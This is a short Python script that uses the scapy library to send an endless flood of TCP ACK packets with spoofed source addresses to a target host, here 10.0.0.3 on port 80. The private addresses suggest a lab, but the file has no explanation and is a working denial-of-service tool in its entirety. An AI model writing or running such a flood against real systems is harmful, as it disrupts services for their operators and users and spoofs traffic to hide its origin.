from scapy.all import *
import random

def ack_flood(target_ip, target_port):
    while True:
        ip = IP(src="10.0.0.%d" % random.randint(10, 250), dst=target_ip)
        tcp = TCP(sport=random.randint(1024,65535), dport=target_port, flags="A")
        pkt = ip/tcp
        send(pkt, verbose=False)

if __name__ == "__main__":
    ack_flood("10.0.0.3", 80)
